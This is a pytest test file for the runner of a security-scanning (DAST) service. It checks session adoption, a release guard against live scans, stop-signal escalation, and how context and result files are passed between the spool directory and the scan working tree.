@pytest.mark.skipif(not PROC_CMDLINE_AVAILABLE, reason="session identity is a Linux /proc boundary")
def test_a_pid_whose_argv_carries_the_run_id_is_adopted(spool_root, tmp_path, monkeypatch):
    """The other direction, so the check is not simply refusing everything."""
    session = _job_session_sleeper()
    try:
        runner = _runner()
        _publish(spool_root)
        runner._claim(spool.run_dir(spool_root, RUN_ID))
        _register_live_session(runner, tmp_path, session.pid)

        adopted = []
        recovery = _recovery(runner, spool_root, tmp_path)
        monkeypatch.setattr(
            recovery,
            "_supervise",
            lambda run_id, sessions, lease: (adopted.append(run_id), lease.close()),
        )

        assert recovery.sweep() == []
        assert adopted == [RUN_ID]
        assert spool.read_exit_status(spool_root, RUN_ID) is None
    finally:
        session.kill()
        session.wait()


@pytest.mark.skipif(not PROC_CMDLINE_AVAILABLE, reason="session identity is a Linux /proc boundary")
def test_the_release_guard_names_a_live_session_and_exits_non_zero(spool_root, tmp_path):
    """`--check-in-flight` is what makes a release refuse rather than sync the tree under a live scan.

    Same predicate as adoption, deliberately: a second spelling of the runner's claim protocol in the
    release shell could not be tested and would drift from this one.
    """
    runner = _runner()
    # A job session, registered under the identity the protocol derives — the same registration the
    # adoption tests use. A hand-spelled identity is one the predicate refuses, so the guard would read
    # "nothing in flight" here while a real session was running.
    session = _job_session_sleeper()
    # As deployed: the runner's runs root is its run tree, where its sessions are registered.
    runs_root = str(tmp_path / "dast" / "runtime" / "runs")
    try:
        Path(runs_root, RUN_ID).mkdir(parents=True)
        _publish(runs_root)
        runner._claim(spool.run_dir(runs_root, RUN_ID))
        _register_live_session(runner, tmp_path, session.pid)

        assert runner.runs_in_flight(runs_root, str(tmp_path)) == [RUN_ID]
        assert (
            runner.main(
                [
                    "check-in-flight",
                    "--runs-root",
                    runs_root,
                    "--project-root",
                    str(tmp_path),
                ]
            )
            == 1
        )
    finally:
        session.kill()
        session.wait()


@pytest.mark.skipif(not PROC_CMDLINE_AVAILABLE, reason="session identity is a Linux /proc boundary")
def test_the_release_guard_sees_a_live_session_with_the_engine_checked_out_apart_from_the_instance(tmp_path):
    """The probe names the engine checkout; the session lives in the instance's run tree it serves."""
    runner = _runner()
    engine_checkout, instance = tmp_path / "engine", tmp_path / "instance"
    engine_checkout.mkdir()
    runs_root = str(instance / "dast" / "runtime" / "runs")
    session = _job_session_sleeper()
    try:
        Path(runs_root, RUN_ID).mkdir(parents=True)
        _publish(runs_root)
        runner._claim(spool.run_dir(runs_root, RUN_ID))
        _register_live_session(runner, instance, session.pid)

        assert runner.main(
            ["check-in-flight", "--runs-root", runs_root, "--project-root", str(engine_checkout)]
        ) == 1
    finally:
        session.kill()
        session.wait()


def test_the_release_guard_passes_when_no_session_is_alive(spool_root, tmp_path):
    """The other direction: a claimed run whose session has gone must not block a release forever."""
    runner = _runner()
    _publish(spool_root)
    runner._claim(spool.run_dir(spool_root, RUN_ID))
    assert runner.runs_in_flight(spool_root, str(tmp_path)) == []
    assert (
        runner.main(
            [
                "check-in-flight",
                "--runs-root",
                spool_root,
                "--project-root",
                str(tmp_path),
            ]
        )
        == 0
    )


def test_a_claim_with_no_pid_at_all_is_settled(spool_root, tmp_path):
    """The runner died between writing the claim and starting the session."""
    runner = _runner()
    _publish(spool_root)
    runner._claim(spool.run_dir(spool_root, RUN_ID))

    assert _recovery(runner, spool_root, tmp_path).sweep() == [RUN_ID]


def test_recovery_never_touches_a_run_that_already_finished(spool_root, tmp_path):
    runner = _runner()
    _publish(spool_root)
    runner._claim(spool.run_dir(spool_root, RUN_ID))
    spool.write_exit_status(spool_root, RUN_ID, 0)

    assert _recovery(runner, spool_root, tmp_path).sweep() == []
    assert spool.read_exit_status(spool_root, RUN_ID) == 0


def test_stop_escalation_signals_the_session_process_group(spool_root, monkeypatch):
    """
    Escalation lives here, not in the gateway: the container cannot see or signal a host pid.
    """
    runner = _runner()
    sentinel = os.path.join(spool.run_dir(spool_root, RUN_ID), run_folder.STOP_SENTINEL_FILENAME)
    Path(sentinel).write_text("", encoding="utf-8")
    signalled = {}

    class _Alive:
        pid = 5150

        def poll(self):
            return None if not signalled else 0

    monkeypatch.setattr(runner.os, "getpgid", lambda pid: pid)
    monkeypatch.setattr(runner.os, "killpg", lambda pgid, sig: signalled.update(pgid=pgid, sig=sig))

    runner.session_processes_mod.watch_for_stop(
        process=_Alive(), sentinel_path=sentinel, grace_seconds=0, poll_seconds=0)

    assert signalled["pgid"] == 5150


def test_no_signal_is_sent_while_no_stop_was_requested(spool_root, monkeypatch):
    runner = _runner()
    sentinel = os.path.join(spool.run_dir(spool_root, RUN_ID), run_folder.STOP_SENTINEL_FILENAME)
    signalled = []

    class _Finishes:
        pid = 5151
        _polls = [None, 0]

        def poll(self):
            return self._polls.pop(0) if self._polls else 0

    monkeypatch.setattr(runner.os, "killpg", lambda *_args: signalled.append(_args))

    runner.session_processes_mod.watch_for_stop(
        process=_Finishes(), sentinel_path=sentinel, grace_seconds=0, poll_seconds=0)

    assert signalled == []


def test_the_runner_bridges_the_integration_context_into_the_tree_the_scan_reads(spool_root, tmp_path):
    """
    `scenario-autonomous.md` reads its only source of target/tier/depth from
    `dast/runtime/runs/<run_id>/integration-context.json` — relative to the tree the scan runs in.
    The gateway writes that file into the SPOOL instead, so without this bridge the session starts
    with no context at all and fails closed for a reason nobody can see from either side.
    """
    runner = _runner()
    _publish(spool_root)
    context = {"target": "orbit-backend", "tier": "test", "depth": "light"}
    with open(os.path.join(spool_root, RUN_ID, "integration-context.json"), "w", encoding="utf-8") as handle:
        json.dump(context, handle)

    runner.execute_run(
        runs_root=spool_root,
        project_root=str(tmp_path),
        run_id=RUN_ID,
        scan_cli="/opt/scan-cli/claude",
        driver_lease=runner.driver_authority_mod.acquire(str(tmp_path), RUN_ID),
        popen=lambda command, **kwargs: _FakeProcess(status=0),
    )

    bridged = tmp_path / "dast" / "runtime" / "runs" / RUN_ID / "integration-context.json"
    assert bridged.is_file(), "the scan session cannot reach the spool; the context must be in its own tree"
    assert json.loads(bridged.read_text(encoding="utf-8")) == {
        **context,
        "execution_policy": {"session_capacity": 1},
    }


def test_the_context_bridge_succeeds_when_the_spool_is_the_scan_tree(tmp_path):
    """A deployment may point the gateway's runtime root at the very tree the scans run in, which makes
    the spool directory and the scan run directory one directory. The context is then already where the
    session reads it — but `copy2` on a file and itself raises, and the bridge answers "" for a failed
    delivery, which is what disables the result hand-back and the stop-sentinel mirror for the rest of
    the run.
    """
    runner = _runner()
    runs_root = tmp_path / "dast" / "runtime" / "runs"
    spool_dir = runs_root / RUN_ID
    spool_dir.mkdir(parents=True)
    context = {"target": "perimeter", "parameters": {"depth": "deep"}}
    (spool_dir / "integration-context.json").write_text(json.dumps(context), encoding="utf-8")

    delivered = runner._bridge_context_into_scan_tree(str(spool_dir), str(tmp_path), RUN_ID)

    assert delivered == str(spool_dir), (
        "the bridge reports a failed delivery for a context that is already in place, so the runner "
        "stops handing the result back and stops mirroring a cooperative stop"
    )
    assert json.loads((spool_dir / "integration-context.json").read_text(encoding="utf-8")) == context


def test_the_result_bridge_is_silent_when_the_spool_is_the_scan_tree(tmp_path, caplog):
    """The other half of the same collapsed topology. `SameFileError` subclasses `OSError`, so without
    the guard each result file is copied onto itself, raises, and is logged as a delivery that failed —
    two exceptions per run in the operator's journal describing a hand-back that in fact succeeded."""
    runner = _runner()
    spool_dir = tmp_path / "dast" / "runtime" / "runs" / RUN_ID
    spool_dir.mkdir(parents=True)
    for filename in (runner.SCAN_RESULT_FILENAME, runner.SCAN_STATE_FILENAME):
        (spool_dir / filename).write_text('{"ok": true}', encoding="utf-8")

    with caplog.at_level(logging.ERROR):
        runner._bridge_result_into_spool(str(spool_dir), str(spool_dir))

    assert not caplog.records, "the result bridge reports a failed hand-back for files that are already in the spool"
    for filename in (runner.SCAN_RESULT_FILENAME, runner.SCAN_STATE_FILENAME):
        assert (spool_dir / filename).read_text(encoding="utf-8") == '{"ok": true}'


def test_a_cooperative_stop_is_mirrored_where_the_session_polls_for_it(spool_root, tmp_path):
    """The gateway writes the sentinel into the spool; the session polls its own run directory. Without
    the mirror a cooperative stop is invisible and only the SIGTERM escalation ever fires."""
    runner = _runner()
    scan_run_dir = tmp_path / "dast" / "runtime" / "runs" / RUN_ID
    scan_run_dir.mkdir(parents=True)
    spool_sentinel = os.path.join(spool_root, RUN_ID, run_folder.STOP_SENTINEL_FILENAME)
    with open(spool_sentinel, "w", encoding="utf-8") as handle:
        handle.write("stop requested\n")

    class _AliveThenGone:
        def __init__(self):
            self.pid = 4242
            self._polls = 0

        def poll(self):
            self._polls += 1
            return None if self._polls < 2 else 0

    runner.session_processes_mod.watch_for_stop(
        process=_AliveThenGone(),
        sentinel_path=spool_sentinel,
        grace_seconds=3600,
        poll_seconds=0,
        mirror_path=str(scan_run_dir / run_folder.STOP_SENTINEL_FILENAME),
    )

    assert (scan_run_dir / run_folder.STOP_SENTINEL_FILENAME).is_file()


@pytest.mark.skipif(os.geteuid() == 0, reason="root reads a mode 0000 directory anyway")
def test_a_spool_the_guard_cannot_read_refuses_rather_than_reporting_it_idle(tmp_path):
    """The spool is mode 0710 owned by the gateway uid, so an account outside the spool group fails
    the listing exactly as a missing directory does. Reported as "nothing running", that is the
    answer that lets a release restart the runner under a live scan."""
    runner = _runner()
    unreadable = tmp_path / "runs"
    unreadable.mkdir(mode=0o000)
    try:
        with pytest.raises(OSError):
            runner.runs_in_flight(str(unreadable), str(tmp_path))
        assert (
            runner.main(
                [
                    "check-in-flight",
                    "--runs-root",
                    str(unreadable),
                    "--project-root",
                    ".",
                ]
            )
            == 2
        )
    finally:
        unreadable.chmod(0o755)


@pytest.mark.skipif(os.geteuid() == 0, reason="root reads a mode 0000 directory anyway")
def test_the_watchdog_still_tolerates_a_spool_it_cannot_read(tmp_path):
    """The other caller's interest is the opposite: recovery retries next poll rather than dying."""
    unreadable = tmp_path / "runs"
    unreadable.mkdir(mode=0o000)
    try:
        recovery = _runner().OrphanRecovery(str(unreadable), ".")
        assert recovery.sweep() == []
    finally:
        unreadable.chmod(0o755)


def test_the_runner_redacts_against_the_store_the_scans_write_into(spool_root, tmp_path, monkeypatch):
    """The runner is handed a spool path and a working tree, and derives the engine's runtime directory
    from the spool's parent — so the credential redactor reads the same store the scans it starts write
    into, rather than whichever tree the ambient environment happens to name.
    """
    project_root = tmp_path / "working-tree"
    (project_root / "dast" / "config").mkdir(parents=True)
    (project_root / "dast" / "config" / "org.yaml").write_text("{}", encoding="utf-8")
    monkeypatch.delenv("DAST_HIST", raising=False)
    monkeypatch.delenv("DAST_DB", raising=False)
    monkeypatch.setenv("DAST_PROJ", str(tmp_path / "somewhere-else"))
    runner = _runner()
    configured = {}
    monkeypatch.setattr(runner.observability, "configure", lambda **kwargs: configured.update(kwargs))
    monkeypatch.setattr(runner, "resolve_scan_cli", lambda supplied: "/usr/bin/true")
    monkeypatch.setattr(runner, "serve", lambda **kwargs: 0)

    assert (
        runner.main(
            [
                "serve",
                "--runs-root",
                str(spool_root),
                "--project-root",
                str(project_root),
                "--once",
            ]
        )
        == 0
    )

    layout = configured["layout"]
    assert layout.history_dir == str(Path(spool_root).parent)
    assert layout.project_root == str(project_root)
    assert configured["service"] == "dast-runner"
    # `stream`, so a hand invocation still says why it refused to serve rather than discarding it.
    assert configured["env"]["DAST_LOG_TARGET"] == "stream"


@pytest.mark.skipif(os.geteuid() == 0, reason="root reads a directory whatever its mode says")
def test_a_runs_root_that_cannot_be_listed_is_not_reported_as_no_run(tmp_path):
    """`None` here means "no run is executing", and a caller acts on it — the review gate stands down,
    a scan gets interrupted. A root that cannot be read is not an answer to that question."""
    unreadable = tmp_path / "runs"
    unreadable.mkdir()
    unreadable.chmod(0o000)
    try:
        with pytest.raises(spool.HostRunSpoolError):
            spool.live_run_id(str(unreadable))
    finally:
        unreadable.chmod(0o755)

    # An absent root is a different fact and keeps its own answer: no spool, so no published run.
    assert spool.live_run_id(str(tmp_path / "never-created")) is None


def test_a_continued_handout_resumes_the_session_it_names_rather_than_opening_one():
    """The engine says which attempt's session a handout continues, and the launch is built for THAT
    attempt: the session is the thing being continued, so a launch keyed on the new attempt would open an
    empty one and the run would pay for the same assignment twice.

    The message differs from a correction's in what it permits. A correction repairs a refused result and
    forbids new work; this one says the material moved and asks for the answer again, which is work.
    """
    continued = scan_launch.resume_job_launch_command(
        scan_launch.build_job_launch_command(
            RUN_ID,
            "skill-audit-1",
            1,
            scan_cli="scan",
            agent_profile="dast-skill-auditor",
            result_schema={"type": "object"},
        )
    )
    fresh = scan_launch.build_job_launch_command(
        RUN_ID,
        "skill-audit-1",
        2,
        scan_cli="scan",
        agent_profile="dast-skill-auditor",
        result_schema={"type": "object"},
    )

    assert "--resume" in continued and "--session-id" not in continued
    assert continued[continued.index("--resume") + 1] == scan_launch.job_session_id(RUN_ID, "skill-audit-1", 1)
    assert fresh[fresh.index("--session-id") + 1] != continued[continued.index("--resume") + 1]

    packet = json.dumps({"schema_version": 1, "prepared_context": {"proposed_path": "x.md"}})
    message = scan_launch.build_continuation_input(packet, "/run/packet.json")

    assert "answer again" in message
    assert packet in message, "a session that is not there to continue gets nothing to work from"


@pytest.mark.parametrize("all_new", [True, False])
def test_a_session_told_everything_new_is_not_sent_the_assignment_it_holds(all_new):
    asked_again = {"reason": "`backend` stopped serving", "is_all_that_is_new": all_new}
    packet = json.dumps({"identity": {"attempt": 2}, "assignment": {"objective": "Prepare the stand"},
                         "prepared_context": {"asked_again": asked_again}})

    message = scan_launch.build_continuation_input(packet, "/run/packet.json")

    assert "`backend` stopped serving" in message
    assert ("Prepare the stand" not in message and "/run/packet.json" in message) is all_new


def test_a_continued_check_is_not_sent_its_skill_invocation_as_text():
    """The runtime expands a slash command only at the start of a message; the session it continues already
    holds the expansion, so the lines stay in the packet and no message opens or breaks on them."""
    packet = json.dumps({"schema_version": 1, "methodology_invocation": ["/checks:xss https://qa.example.test"],
                         "prepared_context": {}})

    message = scan_launch.build_continuation_input(packet, "/run/packet.json")

    assert packet in message
    assert not any(line.startswith("/checks:xss") for line in message.splitlines())
